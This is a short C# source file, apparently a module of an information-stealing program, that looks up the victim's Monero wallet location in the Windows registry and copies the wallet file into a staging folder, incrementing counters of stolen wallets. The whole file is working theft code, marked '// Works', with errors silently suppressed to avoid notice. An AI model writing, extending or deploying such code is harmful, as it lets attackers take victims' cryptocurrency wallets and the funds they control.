using Microsoft.Win32;
using System.IO;

namespace SHARP
{
    class Monero
    {
        public static string base64xmr = "\\Wallets\\Monero\\";
        public static void XMRcoinStr(string directorypath) // Works
        {
            try
            {
                RegistryKey registryKey = Registry.CurrentUser.OpenSubKey("Software").OpenSubKey("monero-project").OpenSubKey("monero-core");
                Directory.CreateDirectory(directorypath + base64xmr);
                string dir = registryKey.GetValue("wallet_path").ToString().Replace("/", "\\");
                Directory.CreateDirectory(directorypath + base64xmr);
                File.Copy(dir, directorypath + base64xmr + dir.Split('\\')[dir.Split('\\').Length - 1]);
                Counting.monero++;
                Counting.Wallets++;
            }
            catch 
            {
                return;
            }

        }
    }
}
